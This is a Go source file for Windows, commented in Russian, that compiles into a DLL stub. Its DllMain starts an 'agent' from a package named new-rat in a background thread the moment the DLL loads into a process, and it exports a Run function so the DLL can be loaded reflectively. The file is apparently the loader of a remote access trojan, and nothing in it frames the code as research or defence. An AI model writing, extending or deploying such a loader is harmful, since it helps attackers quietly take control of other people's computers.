//go:build windows

// Стаб DLL: DllMain(PROCESS_ATTACH) → агент в отдельном потоке.
// Собирается c-shared (cgo), экспортирует DllMain и Run (для рефлекта).
package main

import (
	"log"
	"runtime"
	"sync/atomic"
	"syscall"
	"time"

	agent "github.com/P0leno/new-rat/agent"
)

/*
#include <windows.h>
*/
import "C"

var started atomic.Bool

func launch() {
	if !started.CompareAndSwap(false, true) {
		return
	}
	go func() {
		runtime.LockOSThread()
		defer runtime.UnlockOSThread()
		if err := agent.Run(); err != nil {
			log.Printf("agent.Run: %v", err)
		}
	}()
}

//export DllMain
func DllMain(hinst C.HINSTANCE, reason C.DWORD, _ C.LPVOID) C.BOOL {
	if reason == C.DLL_PROCESS_ATTACH {
		_ = hinst
		launch()
		// даём агенту прочитать конфиг и поднять лог, но не блокируем загрузчик долго
		deadline := time.Now().Add(3 * time.Second)
		for time.Now().Before(deadline) {
			time.Sleep(25 * time.Millisecond)
			break // засыпание в goroutine, дальше не ждём
		}
	}
	return 1
}

//export Run
func Run() C.DWORD {
	launch()
	return 0
}

func main() {}

var _ = syscall.Getpid
